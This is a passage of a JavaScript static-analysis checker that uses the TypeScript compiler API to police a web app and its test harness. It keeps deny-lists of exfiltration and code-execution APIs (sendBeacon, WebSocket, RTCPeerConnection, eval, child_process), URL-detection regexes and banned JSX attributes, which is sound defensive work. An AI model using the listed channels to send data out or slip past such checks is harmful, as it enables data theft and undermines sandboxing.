const ALLOWED_LOC_READS = new Set(['search','pathname','hash','origin'])
const ALLOWED_DOC_PROPS = new Set(['addEventListener','removeEventListener','getElementById','activeElement','body','visibilityState'])
const URL_JSX_ATTRS = new Set(['src','href','action','formaction','poster','srcset','ping','cite','data','imagesrcset',
  'xlinkhref','xlink:href','background','manifest','codebase','archive','longdesc','usemap','profile'])
const BAN_JSX_ATTRS = new Set(['dangerouslysetinnerhtml','style','srcdoc','attributionsrc','browsingtopics'])
const HARNESS_BROWSER_IMPORTS = new Set(['react','react-dom/client','@testing-library/react','@tanstack/react-router','vitest','axe-core','dom-accessibility-api','jsdom'])
const HARNESS_CHROMIUM_IMPORTS = new Set(['node:crypto','node:child_process','node:fs','node:fs/promises','node:os','node:path','node:string_decoder','node:url','node:timers/promises','node:util'])
const HARNESS_ALLOWED_DYN_IMPORTS = new Set(['axe-core','vite'])
const HARNESS_BAN_IDS = new Set(['WebSocket','EventSource','XMLHttpRequest','sendBeacon','eval','Function','importScripts',
  'RTCPeerConnection','webkitRTCPeerConnection','mozRTCPeerConnection','WebTransport','Worker','SharedWorker',
  'fromCharCode','fromCodePoint','atob','Reflect','Audio','FontFace','CSSStyleSheet','setHTMLUnsafe','parseHTMLUnsafe',
  'open','Image','navigation','fetchLater'])
const ALLOWED_EXT_JSX = {
  react: new Set(['StrictMode','Fragment','Suspense']),
  '@tanstack/react-router': new Set(['Link','Outlet','RouterProvider']),
}
const HARNESS_LOC_READS = new Set(['href','origin','pathname','search','hash','protocol'])
const ALLOWED_CHROMIUM_SPAWN_FLAGS = new Set([
  '--headless','--disable-gpu','--remote-debugging-pipe','--no-first-run','--disable-background-networking',
  '--disable-component-update','--disable-sync','--disable-background-timer-throttling',
  '--host-resolver-rules=MAP * ~NOTFOUND','about:blank',
])
const HARNESS_BAN_PROPS = new Set(['constructor','__proto__','sendBeacon','setHTMLUnsafe','parseHTMLUnsafe',
  'getOwnPropertyDescriptor','getOwnPropertyDescriptors','getPrototypeOf','defineProperty','defineProperties','setPrototypeOf',
  'setAttribute','setAttributeNS','setAttributeNode','setAttributeNodeNS','createAttribute','createAttributeNS',
  'setProperty','createContextualFragment','replaceSync',
  'getBuiltinModule','mainModule','binding','_linkedBinding','dlopen','open','assign','fetch','replace','navigate',
  'navigation','Image','webkitRTCPeerConnection','mozRTCPeerConnection','fetchLater','styleSheets','sheet','insertRule','addRule','location'])
const HARNESS_HOSTS = new Set(['globalThis','window','self','top','parent','frames','opener','document','navigator','location','process','Function','Object','Reflect'])
const EXT_URL = /(?<![a-z0-9+.-])(?:(?:https?|wss?|ftp|file)\s*:\s*(?:[\/\\]|[^\s'"<>)}\]])|(?:blob|filesystem|stun|turns?|javascript|vbscript|data)\s*:)|(?:\/\/|\/\\|\\\/|\\\\)/i
const LOOP_URL = /^(?:https?|wss?):\/\/(?:127\.0\.0\.1|localhost|\[::1\])(?::\d+)?(?:[/?#]|$)/i
const TEL_RE = /^tel:[0-9+\-]+$/i
const CDP_WILD = new Set(['http://*','https://*','ws://*','wss://*'])
const ALLOWED_BROWSER_CSP = `<meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data:; frame-src 'self' about:">`
const normUrl = s => s.replace(/[\x00-\x1f]+/g, '').replace(/^ +| +$/g, '')
const hasExtUrl = s => EXT_URL.test(normUrl(s))
const isStrictLoopback = s => s === normUrl(s) && LOOP_URL.test(s)
const kindFor = f => f.endsWith('.tsx') ? ts.ScriptKind.TSX : f.endsWith('.jsx') ? ts.ScriptKind.JSX
  : /\.(?:m?js|cjs)$/.test(f) ? ts.ScriptKind.JS : ts.ScriptKind.TS
const unwrap = n => { while (n && (ts.isParenthesizedExpression(n) || ts.isAsExpression(n) || ts.isSatisfiesExpression(n) || ts.isNonNullExpression(n))) n = n.expression; return n }
const cstr = n => { n = unwrap(n); if (!n) return null; if (ts.isStringLiteral(n) || ts.isNoSubstitutionTemplateLiteral(n)) return n.text; if (ts.isBinaryExpression(n) && n.operatorToken.kind === ts.SyntaxKind.PlusToken) { const l = cstr(n.left), r = cstr(n.right); return l !== null && r !== null ? l + r : null } return null }
const foldText = n => { n = unwrap(n); if (!n) return null; if (ts.isStringLiteral(n) || ts.isNoSubstitutionTemplateLiteral(n)) return n.text; if (ts.isTemplateExpression(n)) return n.head.text + n.templateSpans.map(s => 'X' + s.literal.text).join(''); if (ts.isBinaryExpression(n) && n.operatorToken.kind === ts.SyntaxKind.PlusToken) { const l = foldText(n.left), r = foldText(n.right); return l !== null || r !== null ? (l ?? 'X') + (r ?? 'X') : null } return null }
const visit = (n, fn) => { fn(n); ts.forEachChild(n, c => visit(c, fn)) }
const lineOf = (sf, n) => sf.getLineAndCharacterOfPosition(n.getStart(sf)).line + 1
const okApiLit = s => { const u = normUrl(s); return typeof s === 'string' && u.startsWith('/api/') && !u.startsWith('//') && !u.startsWith('/\\') && !EXT_URL.test(u) }
const okHrefLit = s => { const u = normUrl(s); return u === '' || u.startsWith('#') || TEL_RE.test(u) || (u.startsWith('/') && !u.startsWith('//') && !u.startsWith('/\\') && !EXT_URL.test(u)) }
const isExp = n => { for (let c = n; c && !ts.isSourceFile(c); c = c.parent) { if (ts.canHaveModifiers(c) && ts.getModifiers(c)?.some(m => m.kind === ts.SyntaxKind.ExportKeyword)) return true; if (ts.isVariableStatement(c) || ts.isFunctionDeclaration(c) || ts.isClassDeclaration(c)) break } return false }
const bind = (file, text) => {
  const sf = ts.createSourceFile(file, text, ts.ScriptTarget.Latest, true, kindFor(file))
  if (sf.parseDiagnostics?.length) return { error: `${file}: parse error: ${ts.flattenDiagnosticMessageText(sf.parseDiagnostics[0].messageText, ' ')}` }
  const opts = { noLib: true, noResolve: true, allowJs: true }
  return { sf, checker: ts.createProgram([file], opts, { ...ts.createCompilerHost(opts), getSourceFile: n => n === file ? sf : undefined }).getTypeChecker() }
}
const badImport = (from, spec) => {
  const raw = spec.split('?')[0].split('#')[0]
  if (/(?:^|\/)(?:dist|\.cache|node_modules)(?:\/|$)/.test(raw)) return true
  const b = path.posix.normalize(path.posix.join(path.posix.dirname(from), raw))
  const stem = b.replace(/\.(?:tsx?|m?js|cjs|jsx|mts|cts)$/i, '')
  return /(?:^|\/)(?:dist|\.cache|node_modules)(?:\/|$)/.test(b) || /\.test(?:\.[^/]+)?$/.test(b) || HARNESS.has(b) || ['.ts','.tsx','.js','.mjs','.cjs','.jsx','.mts','.cts','.d.mts'].some(e => HARNESS.has(b + e) || HARNESS.has(stem + e))
}
const hasSkipDirRelImport = spec => /(?:^|\/)(?:dist|\.cache|node_modules)(?:\/|$)/.test(spec.split('?')[0].split('#')[0])
const isStrExpr = (e, sf, symOf, reassigned, file, seen = new Set()) => {
  e = unwrap(e); if (!e) return false
  if (ts.isStringLiteral(e) || ts.isNoSubstitutionTemplateLiteral(e) || ts.isTemplateExpression(e)) return true
  if (ts.isBinaryExpression(e) && e.operatorToken.kind === ts.SyntaxKind.QuestionQuestionToken) return isStrExpr(e.right, sf, symOf, reassigned, file, seen)
  if (ts.isBinaryExpression(e) && e.operatorToken.kind === ts.SyntaxKind.PlusToken) return isStrExpr(e.left, sf, symOf, reassigned, file, seen) || isStrExpr(e.right, sf, symOf, reassigned, file, seen)
  if (ts.isCallExpression(e)) {
    const ce = unwrap(e.expression)
    if (ts.isIdentifier(ce) && ce.text === 'String') return true
    if (ts.isPropertyAccessExpression(ce) && ce.name.text === 'replace' && e.arguments.length === 2) return isStrExpr(ce.expression, sf, symOf, reassigned, file, seen)
    return false
  }
  if (ts.isIdentifier(e)) {
    const s = symOf(e); if (!s || seen.has(s) || s.declarations?.length !== 1) return false
    const d = s.declarations[0], ns = new Set(seen); ns.add(s)
    if (ts.isParameter(d) && d.type?.kind === ts.SyntaxKind.StringKeyword) return true
    if (ts.isVariableDeclaration(d) && !!(d.parent.flags & ts.NodeFlags.Const) && !reassigned.has(s)) {
      if (isStrExpr(d.initializer, sf, symOf, reassigned, file, ns)) return true
      if (file === 'web/src/a11y.chromium.mjs') {
        const init = unwrap(d.initializer)
        if (init && ts.isAwaitExpression(init)) {
          const aw = unwrap(init.expression)
          if (aw && ts.isCallExpression(aw) && ts.isIdentifier(aw.expression) && aw.expression.text === 'readFile') return true
        }
      }
    }
    if (file === 'web/src/a11y.chromium.mjs' && ts.isBindingElement(d) && ts.isIdentifier(d.name) && d.name.text === 'code') {
      const vd = d.parent?.parent
      if (vd && ts.isVariableDeclaration(vd) && vd.initializer) {
        const init = unwrap(vd.initializer)
        if (ts.isAwaitExpression(init) && ts.isCallExpression(unwrap(init.expression)) && ts.isIdentifier(unwrap(init.expression).expression) && unwrap(init.expression).expression.text === 'bundleFixture') return true
      }
    }
  }
  return false
}
const isSafeStaticTagExpr = e => {
  e = unwrap(e); if (!e) return false
  const s = cstr(e); if (s !== null) return SAFE_DYNAMIC_JSX_TAGS.has(s)
  if (ts.isConditionalExpression(e)) return isSafeStaticTagExpr(e.whenTrue) && isSafeStaticTagExpr(e.whenFalse)
  return false
}
const isPureDataConst = (e, sf, symOf, reassigned, mutatedObjs) => {
  e = unwrap(e); if (!e || !ts.isIdentifier(e)) return false
  const s = symOf(e); if (!s || reassigned.has(s) || mutatedObjs.has(s) || s.declarations?.length !== 1) return false
  const d = s.declarations[0]
  return ts.isVariableDeclaration(d) && !!(d.parent.flags & ts.NodeFlags.Const) && isPureDataLit(d.initializer)
}
const isFnOrAnyBase = (base, sf, symOf) => {
  base = unwrap(base); if (!base) return false
  if (ts.isArrowFunction(base) || ts.isFunctionExpression(base)) return true
  if (ts.isIdentifier(base)) {
    const d = symOf(base)?.declarations?.[0]
    if (!d) return false
    if (ts.isFunctionDeclaration(d)) return true
    if ((ts.isParameter(d) || ts.isVariableDeclaration(d)) && d.type?.kind === ts.SyntaxKind.AnyKeyword) return true
    if (ts.isVariableDeclaration(d) && d.initializer) {
      const init = unwrap(d.initializer)
      if (ts.isArrowFunction(init) || ts.isFunctionExpression(init)) return true
    }
  }
  return false
}
const isSpoofableNumericRecv = (recv, sf, symOf) => {
  recv = unwrap(recv); if (!recv) return true
  if (ts.isObjectLiteralExpression(recv)) return true
  if (ts.isIdentifier(recv)) {
    const d = symOf(recv)?.declarations?.[0]
    if (!d) return false
    if ((ts.isParameter(d) || ts.isVariableDeclaration(d)) && d.type?.kind === ts.SyntaxKind.AnyKeyword) return true
    if (ts.isVariableDeclaration(d) && d.initializer && ts.isObjectLiteralExpression(unwrap(d.initializer))) return true
  }
  return false
}
const isForLoopNumCounter = (d, sf, symOf, reassigned, seen) => {
  if (!ts.isVariableDeclaration(d) || !ts.isIdentifier(d.name) || !d.initializer || !ts.isNumericLiteral(unwrap(d.initializer))) return false
  const vdl = d.parent, fsNode = vdl?.parent
  if (!ts.isVariableDeclarationList(vdl) || !ts.isForStatement(fsNode) || fsNode.initializer !== vdl) return false
  const sym = symOf(d.name)
  let ok = true
  visit(fsNode, node => {
    if (!ok) return
    if (ts.isBinaryExpression(node) && isAssignOp(node.operatorToken.kind) && ts.isIdentifier(unwrap(node.left)) && symOf(unwrap(node.left)) === sym) {
      if (!(node.operatorToken.kind === ts.SyntaxKind.PlusEqualsToken && isNumericIdx(node.right, sf, symOf, reassigned, seen))) ok = false
    }
  })
  return ok
}
const isArrayCbIndexParam = d => {
  if (!ts.isParameter(d)) return false
  const fn = d.parent
  if (!(ts.isArrowFunction(fn) || ts.isFunctionExpression(fn)) || fn.parameters[1] !== d) return false
  const call = fn.parent
  return ts.isCallExpression(call) && call.arguments[0] === fn && ts.isPropertyAccessExpression(call.expression)
    && /^(?:map|forEach|filter|some|every|find|findIndex|flatMap)$/.test(call.expression.name.text)
}
const isNumericIdx = (e, sf, symOf, reassigned, seen = new Set()) => {
  e = unwrap(e); if (!e) return false
  if (ts.isNumericLiteral(e)) return true
  if (ts.isPrefixUnaryExpression(e) && (e.operator === ts.SyntaxKind.MinusToken || e.operator === ts.SyntaxKind.PlusToken)) return isNumericIdx(e.operand, sf, symOf, reassigned, seen)
  if (ts.isConditionalExpression(e)) return isNumericIdx(e.whenTrue, sf, symOf, reassigned, seen) && isNumericIdx(e.whenFalse, sf, symOf, reassigned, seen)
  if (ts.isBinaryExpression(e) && (e.operatorToken.kind === ts.SyntaxKind.PlusToken || e.operatorToken.kind === ts.SyntaxKind.MinusToken || e.operatorToken.kind === ts.SyntaxKind.SlashToken || e.operatorToken.kind === ts.SyntaxKind.AsteriskToken)) {
    return isNumericIdx(e.left, sf, symOf, reassigned, seen) && isNumericIdx(e.right, sf, symOf, reassigned, seen)
  }
  if (ts.isCallExpression(e) && ts.isPropertyAccessExpression(e.expression)) {
    const mn = e.expression.name.text
    if (/^(?:ceil|floor|round|trunc|abs|max|min)$/.test(mn) && ts.isIdentifier(unwrap(e.expression.expression)) && unwrap(e.expression.expression).text === 'Math' && !(symOf(unwrap(e.expression.expression))?.declarations?.some(d => d.getSourceFile() === sf))) return true
    if (/^(?:findIndex|indexOf|lastIndexOf)$/.test(mn)) return !isSpoofableNumericRecv(e.expression.expression, sf, symOf)
  }
  if (ts.isPropertyAccessExpression(e) && e.name.text === 'length') {
    return !isSpoofableNumericRecv(e.expression, sf, symOf)
  }
  if (ts.isIdentifier(e)) {
    const s = symOf(e); if (!s || seen.has(s) || s.declarations?.length !== 1) return false
    const d = s.declarations[0], ns = new Set(seen); ns.add(s)
    if (isArrayCbIndexParam(d) && !reassigned.has(s)) return true
    if (isForLoopNumCounter(d, sf, symOf, reassigned, ns)) return true
    if (!reassigned.has(s) && ts.isVariableDeclaration(d) && !!(d.parent.flags & ts.NodeFlags.Const)) return isNumericIdx(d.initializer, sf, symOf, reassigned, ns)
  }
  return false
}
const isSafeLiteralForOfVar = (e, sf, symOf, reassigned) => {
  e = unwrap(e); if (!e || !ts.isIdentifier(e)) return false
  const s = symOf(e); if (!s || reassigned.has(s) || s.declarations?.length !== 1) return false
  const d = s.declarations[0]
  if (!ts.isVariableDeclaration(d) || !(d.parent.flags & ts.NodeFlags.Const)) return false
  const forOf = d.parent?.parent
  if (!ts.isForOfStatement(forOf) || forOf.initializer !== d.parent) return false
  const arr = unwrap(forOf.expression)
  return ts.isArrayLiteralExpression(arr) && arr.elements.length > 0 && arr.elements.every(el => { const k = cstr(el); return k !== null && !BAN_KEYS.has(k) })
}
const isSafeComponentDecl = (d, sf, symOf) => {
  if (!d) return false
  if (ts.isFunctionDeclaration(d) || ts.isClassDeclaration(d)) return true
  if (ts.isVariableDeclaration(d) && !!(d.parent.flags & ts.NodeFlags.Const) && d.initializer) {
    const init = unwrap(d.initializer)
    return ts.isArrowFunction(init) || ts.isFunctionExpression(init) || isSafeStaticTagExpr(init)
      || (ts.isCallExpression(init) && ts.isIdentifier(init.expression) && init.expression.text === 'createContext')
  }
  return false
}
const resolveShippedTarget = (fromFile, spec, table) => {
  const raw = spec.split('?')[0].split('#')[0]
  const base = path.posix.normalize(path.posix.join(path.posix.dirname(fromFile), raw))
  const cands = [base, ...['.tsx','.ts','.jsx','.js','.mts','.cts','/index.tsx','/index.ts'].map(ext => base + ext)]
  return cands.find(c => table.has(c)) ?? null
}
const buildExportedComponentTable = filesObj => {
  const table = new Map()
  for (const [file, text] of Object.entries(filesObj || {})) {
    const { sf, checker, error } = bind(file, text); if (error) continue
    const symOf = n => checker.getSymbolAtLocation(n)
    const exp = new Set()
    for (const st of sf.statements) {
      const mods = ts.canHaveModifiers(st) ? ts.getModifiers(st) : undefined
      const hasExp = mods?.some(m => m.kind === ts.SyntaxKind.ExportKeyword)
      const hasDef = mods?.some(m => m.kind === ts.SyntaxKind.DefaultKeyword)
      if (hasExp && ts.isFunctionDeclaration(st)) {
        if (st.name) exp.add(st.name.text)
        if (hasDef) exp.add('default')
      } else if (hasExp && ts.isClassDeclaration(st)) {
        if (st.name) exp.add(st.name.text)
        if (hasDef) exp.add('default')
      } else if (hasExp && ts.isVariableStatement(st)) {
        for (const d of st.declarationList.declarations) {
          if (ts.isIdentifier(d.name) && isSafeComponentDecl(d, sf, symOf)) exp.add(d.name.text)
        }
      } else if (ts.isExportAssignment(st) && !st.isExportEquals) {
        const e = unwrap(st.expression)
        if (ts.isArrowFunction(e) || ts.isFunctionExpression(e) || ts.isClassExpression(e) || isSafeStaticTagExpr(e)) exp.add('default')
        else if (ts.isIdentifier(e) && isSafeComponentDecl(symOf(e)?.declarations?.[0], sf, symOf)) exp.add('default')
      } else if (ts.isExportDeclaration(st) && !st.moduleSpecifier && st.exportClause && ts.isNamedExports(st.exportClause)) {
        for (const el of st.exportClause.elements) {
          const local = checker.getExportSpecifierLocalTargetSymbol(el)
          if (local && isSafeComponentDecl(local.declarations?.[0], sf, symOf)) exp.add(el.name.text)
        }
      }
    }
    table.set(file, exp)
  }
  return table
}
const isApprovedUpperJsxTag = (tagId, file, sf, symOf, reassigned, exportedComponents) => {
  const tsSym = symOf(tagId)
  const d = tsSym && !reassigned.has(tsSym) && tsSym.declarations?.length === 1 ? tsSym.declarations[0] : null
  if (!d) return false
  if (isSafeComponentDecl(d, sf, symOf)) return true
  if (ts.isImportSpecifier(d) || ts.isImportClause(d)) {
    let imp = d
    while (imp && !ts.isImportDeclaration(imp)) imp = imp.parent
    if (!imp || !ts.isStringLiteral(imp.moduleSpecifier)) return false
    const sp = imp.moduleSpecifier.text
    const orig = ts.isImportClause(d) ? 'default' : (d.propertyName ?? d.name).text
    if (!sp.startsWith('.')) return !!ALLOWED_EXT_JSX[sp]?.has(orig)
    const target = resolveShippedTarget(file, sp, exportedComponents)
    return !!target && !!exportedComponents.get(target)?.has(orig)
  }
  return false
}
const isSafeLiteralArrayEveryParam = (e, sf, symOf, mutatedObjs) => {
  e = unwrap(e); if (!e || !ts.isIdentifier(e)) return false
  const s = symOf(e); if (!s || s.declarations?.length !== 1) return false
  const d = s.declarations[0]
  if (!ts.isParameter(d)) return false
  const fn = d.parent
  if (!(ts.isArrowFunction(fn) || ts.isFunctionExpression(fn)) || fn.parameters[0] !== d) return false
  const call = fn.parent
  if (!ts.isCallExpression(call) || call.arguments[0] !== fn || !ts.isPropertyAccessExpression(call.expression) || !/^(?:every|some|map|flatMap|forEach|find|filter)$/.test(call.expression.name.text)) return false
  let arr = unwrap(call.expression.expression)
  if (ts.isIdentifier(arr)) {
    const as = symOf(arr)
    if (!as || mutatedObjs.has(as) || as.declarations?.length !== 1) return false
    const ad = as.declarations[0]
    if (ts.isVariableDeclaration(ad) && !!(ad.parent.flags & ts.NodeFlags.Const) && ad.initializer) arr = unwrap(ad.initializer)
  }
  return ts.isArrayLiteralExpression(arr) && arr.elements.length > 0 && arr.elements.every(el => { const k = cstr(el); return k !== null && !BAN_KEYS.has(k) })
}
const resolveConstStr = (e, symOf, reassigned, seen = new Set()) => {
  const lit = cstr(e); if (lit !== null) return lit
  e = unwrap(e); if (!e || !ts.isIdentifier(e)) return null
  const s = symOf(e); if (!s || seen.has(s) || reassigned.has(s) || s.declarations?.length !== 1) return null
  const d = s.declarations[0], ns = new Set(seen); ns.add(s)
  return ts.isVariableDeclaration(d) && !!(d.parent.flags & ts.NodeFlags.Const) ? resolveConstStr(d.initializer, symOf, reassigned, ns) : null
}
const isBlockedWildcard = (n, sf) => { const a = n.parent, p = a?.parent, o = p?.parent, c = o?.parent; return ts.isArrayLiteralExpression(a) && ts.isPropertyAssignment(p) && p.name.getText(sf) === 'urls' && ts.isObjectLiteralExpression(o) && ts.isCallExpression(c) && c.arguments[1] === o && cstr(c.arguments[0]) === 'Network.setBlockedURLs' && ts.isIdentifier(c.expression) && c.expression.text === 'session' }
const isAssignOp = k => k >= ts.SyntaxKind.FirstAssignment && k <= ts.SyntaxKind.LastAssignment
const collectLhsSyms = (n, symOf, set) => {
  n = unwrap(n); if (!n) return
  if (ts.isIdentifier(n)) { const s = symOf(n); if (s) set.add(s) }
  else if (ts.isArrayLiteralExpression(n)) n.elements.forEach(e => collectLhsSyms(ts.isSpreadElement(e) ? e.expression : ts.isBinaryExpression(e) ? e.left : e, symOf, set))
  else if (ts.isObjectLiteralExpression(n)) n.properties.forEach(p => {
    if (ts.isShorthandPropertyAssignment(p)) { const s = symOf(p.name); if (s) set.add(s) }
    else if (ts.isPropertyAssignment(p)) collectLhsSyms(ts.isBinaryExpression(p.initializer) ? p.initializer.left : p.initializer, symOf, set)
    else if (ts.isSpreadAssignment(p)) collectLhsSyms(p.expression, symOf, set)
  })
}
const bindingKey = (n, sf) => {
  const pn = n.propertyName ?? n.name
  if (ts.isStringLiteral(pn) || ts.isNoSubstitutionTemplateLiteral(pn)) return pn.text
  if (ts.isComputedPropertyName(pn)) return cstr(pn.expression)
  return pn.getText(sf)
}
const isReactHookDeps = (ident, sf) => {
  const arr = ident.parent, call = arr?.parent
  return ts.isArrayLiteralExpression(arr) && ts.isCallExpression(call) && call.arguments[1] === arr
    && ts.isIdentifier(call.expression) && /^(?:useEffect|useLayoutEffect|useCallback|useMemo)$/.test(call.expression.text)
}

const isPureDataLit = e => {
  e = unwrap(e); if (!e) return false
  if (cstr(e) !== null || ts.isNumericLiteral(e)) return true
  if (e.kind === ts.SyntaxKind.TrueKeyword || e.kind === ts.SyntaxKind.FalseKeyword || e.kind === ts.SyntaxKind.NullKeyword) return true
  if (ts.isArrayLiteralExpression(e)) return e.elements.every(isPureDataLit)
  if (ts.isObjectLiteralExpression(e)) return e.properties.every(p => {
    if (!ts.isPropertyAssignment(p)) return false
    const k = ts.isStringLiteral(p.name) || ts.isNoSubstitutionTemplateLiteral(p.name) || ts.isNumericLiteral(p.name) ? p.name.text : ts.isIdentifier(p.name) ? p.name.text : null
    return k !== null && k !== '__proto__' && k !== 'constructor' && isPureDataLit(p.initializer)
  })
  return false
}
const isUnshadowedObject = (e, sf, symOf) => {
  e = unwrap(e)
  return !!e && ts.isIdentifier(e) && e.text === 'Object'
    && !(symOf(e)?.declarations?.some(d => d.getSourceFile() === sf))
}
const isPurePropChain = e => { e = unwrap(e); return !!e && (ts.isIdentifier(e) || (ts.isPropertyAccessExpression(e) && isPurePropChain(e.expression))) }
const hasOwnConjunct = (cond, objSym, keyText, sf, symOf) => {
  cond = unwrap(cond); if (!cond) return false
  if (ts.isBinaryExpression(cond) && cond.operatorToken.kind === ts.SyntaxKind.AmpersandAmpersandToken) {
    return hasOwnConjunct(cond.left, objSym, keyText, sf, symOf) || hasOwnConjunct(cond.right, objSym, keyText, sf, symOf)
  }
  return ts.isCallExpression(cond) && ts.isPropertyAccessExpression(cond.expression) && cond.expression.name.text === 'hasOwn'
    && isUnshadowedObject(cond.expression.expression, sf, symOf)
    && cond.arguments.length === 2
    && ts.isIdentifier(unwrap(cond.arguments[0])) && symOf(unwrap(cond.arguments[0])) === objSym
    && isPurePropChain(cond.arguments[1]) && unwrap(cond.arguments[1]).getText(sf) === keyText
}
const isSafePureDataOwnElem = (node, sf, symOf, reassigned, mutatedObjs, mutatedProps) => {
  const e = unwrap(node); if (!e || !ts.isElementAccessExpression(e)) return false
  const obj = unwrap(e.expression); if (!ts.isIdentifier(obj)) return false
  const s = symOf(obj); if (!s || reassigned.has(s) || mutatedObjs.has(s) || s.declarations?.length !== 1) return false
  const d = s.declarations[0]
  if (!(ts.isVariableDeclaration(d) && !!(d.parent.flags & ts.NodeFlags.Const) && isPureDataLit(d.initializer))) return false
  const keyExpr = unwrap(e.argumentExpression)
  if (!isPurePropChain(keyExpr)) return false
  const chainProps = []
  let keyRoot = keyExpr
  while (ts.isPropertyAccessExpression(keyRoot)) { chainProps.push(keyRoot.name.text); keyRoot = unwrap(keyRoot.expression) }
  if (!ts.isIdentifier(keyRoot)) return false
  const ks = symOf(keyRoot)
  if (!ks || reassigned.has(ks) || ks.declarations?.length !== 1) return false
  const kd = ks.declarations[0]
  const keyImmutableDecl = ts.isParameter(kd) || (ts.isVariableDeclaration(kd) && !!(kd.parent.flags & ts.NodeFlags.Const))
  if (!keyImmutableDecl) return false
  const kMut = mutatedProps.get(ks)
  if (kMut && (kMut.has('*') || chainProps.some(p => kMut.has(p)))) return false
  const keyText = keyExpr.getText(sf)
  for (let cur = e; cur?.parent; cur = cur.parent) {
    if (ts.isIfStatement(cur.parent) && cur.parent.thenStatement === cur && hasOwnConjunct(cur.parent.expression, s, keyText, sf, symOf)) return true
  }
  return false
}
const isNonNumElem = n => { const e = unwrap(n); return !!e && ts.isElementAccessExpression(e) && !ts.isNumericLiteral(unwrap(e.argumentExpression)) }
const makeNullProtoChecker = (sf, symOf, reassigned) => {
  const isNullProto = (e, seen = new Set()) => {
    e = unwrap(e); if (!e) return false
    if (ts.isCallExpression(e)) {
      if (ts.isPropertyAccessExpression(e.expression) && e.expression.name.text === 'create'
        && isUnshadowedObject(e.expression.expression, sf, symOf)
        && e.arguments.length === 1 && unwrap(e.arguments[0]).kind === ts.SyntaxKind.NullKeyword) return true
      if (ts.isIdentifier(e.expression)) {
        const s = symOf(e.expression); if (!s || seen.has(s) || reassigned.has(s) || s.declarations?.length !== 1) return false
        const d = s.declarations[0], ns = new Set(seen); ns.add(s)
        const fn = ts.isVariableDeclaration(d) && !!(d.parent.flags & ts.NodeFlags.Const) ? unwrap(d.initializer) : d
        if (ts.isArrowFunction(fn) && !ts.isBlock(fn.body)) return isNullProto(fn.body, ns)
        if ((ts.isFunctionDeclaration(fn) || ts.isArrowFunction(fn) || ts.isFunctionExpression(fn)) && fn.body && ts.isBlock(fn.body)) {
          const rets = []
          const findRets = node => {
            if (node !== fn && ts.isFunctionLike(node)) return
            if (ts.isReturnStatement(node)) rets.push(node.expression)
            ts.forEachChild(node, findRets)
          }
          findRets(fn.body)
          return rets.length > 0 && rets.every(r => isNullProto(r, ns))
        }
      }
      return false
    }
    if (ts.isIdentifier(e)) {
      const s = symOf(e); if (!s || seen.has(s) || reassigned.has(s) || s.declarations?.length !== 1) return false
      const d = s.declarations[0], ns = new Set(seen); ns.add(s)
      return ts.isVariableDeclaration(d) && !!(d.parent.flags & ts.NodeFlags.Const) && isNullProto(d.initializer, ns)
    }
    return false
  }
  return isNullProto
}
const resolveLocalFn = (e, symOf) => {
  e = unwrap(e); if (!e) return null
  if (ts.isArrowFunction(e) || ts.isFunctionExpression(e)) return e
  if (ts.isIdentifier(e)) {
    const d = symOf(e)?.declarations?.length === 1 ? symOf(e).declarations[0] : null
    if (!d) return null
    if (ts.isFunctionDeclaration(d)) return d
    if (ts.isVariableDeclaration(d) && d.initializer) {
      const init = unwrap(d.initializer)
      if (ts.isArrowFunction(init) || ts.isFunctionExpression(init)) return init
    }
  }
  return null
}
const addBindingSyms = (pat, symOf, set) => {
  let changed = false
  const add = s => { if (s && !set.has(s)) { set.add(s); changed = true } }
  const walk = p => {
    if (!p) return
    if (ts.isIdentifier(p)) { add(symOf(p)); return }
    if (ts.isObjectBindingPattern(p) || ts.isArrayBindingPattern(p)) p.elements.forEach(el => { if (!ts.isOmittedExpression(el)) walk(el.name) })
  }
  walk(pat)
  return changed
}
const buildDynElemTaint = (sf, symOf, isSafeElem) => {
  const dynElemSyms = new Set(), taintedProps = new Map(), taintedCalls = new Set(), taintedArrSyms = new Set(), taintedPromises = new Set(), taintedContainers = new Set()
  const addSym = s => { if (s && !dynElemSyms.has(s)) { dynElemSyms.add(s); return true } return false }
  const addProp = (s, k) => {
    if (!s || !k) return false
    let m = taintedProps.get(s); if (!m) { m = new Set(); taintedProps.set(s, m) }
    if (!m.has(k)) { m.add(k); return true }
    return false
  }
  const addCont = x => { if (x && !taintedContainers.has(x)) { taintedContainers.add(x); return true } return false }
  const isTainted = e => {
    e = unwrap(e); if (!e) return false
    if (isNonNumElem(e) && !isSafeElem(e)) return true
    if (ts.isIdentifier(e) && dynElemSyms.has(symOf(e))) return true
    if (ts.isCallExpression(e) && taintedCalls.has(e)) return true
    if (ts.isPropertyAccessExpression(e) && ts.isIdentifier(unwrap(e.expression)) && taintedProps.get(symOf(unwrap(e.expression)))?.has(e.name.text)) return true
    if (ts.isConditionalExpression(e)) return isTainted(e.whenTrue) || isTainted(e.whenFalse)
    if (ts.isBinaryExpression(e) && (e.operatorToken.kind === ts.SyntaxKind.BarBarToken || e.operatorToken.kind === ts.SyntaxKind.AmpersandAmpersandToken || e.operatorToken.kind === ts.SyntaxKind.QuestionQuestionToken || e.operatorToken.kind === ts.SyntaxKind.CommaToken)) {
      return isTainted(e.left) || isTainted(e.right)
    }
    return false
  }
  const isTaintedArr = e => {
    e = unwrap(e); if (!e) return false
    if (ts.isArrayLiteralExpression(e)) return e.elements.some(el => isTainted(el) || isTaintedArr(el))
    return ts.isIdentifier(e) && (taintedArrSyms.has(symOf(e)) || taintedContainers.has(symOf(e)))
  }
  const isTaintedContainer = e => {
    e = unwrap(e); if (!e) return false
    return taintedContainers.has(e) || isTaintedArr(e) || (ts.isIdentifier(e) && taintedContainers.has(symOf(e)))
  }
  const fnReturnsTainted = fn => {
    if (!fn?.body) return false
    if (!ts.isBlock(fn.body)) return isTainted(fn.body)
    let hit = false
    const scan = node => {
      if (hit || (node !== fn && ts.isFunctionLike(node))) return
      if (ts.isReturnStatement(node) && isTainted(node.expression)) { hit = true; return }
      ts.forEachChild(node, scan)
    }
    scan(fn.body)
    return hit
  }
  let changed = true, passes = 0
  while (changed && passes++ < 16) {
    changed = false
    visit(sf, n => {
      if (ts.isNewExpression(n) && n.arguments?.some(a => isTainted(a) || isTaintedContainer(a))) {
        if (addCont(n)) changed = true
      }
      if (ts.isForOfStatement(n) && isTaintedContainer(n.expression)) {
        if (ts.isVariableDeclarationList(n.initializer)) {
          for (const d of n.initializer.declarations) if (addBindingSyms(d.name, symOf, dynElemSyms)) changed = true
        } else {
          const tmp = new Set(); collectLhsSyms(n.initializer, symOf, tmp)
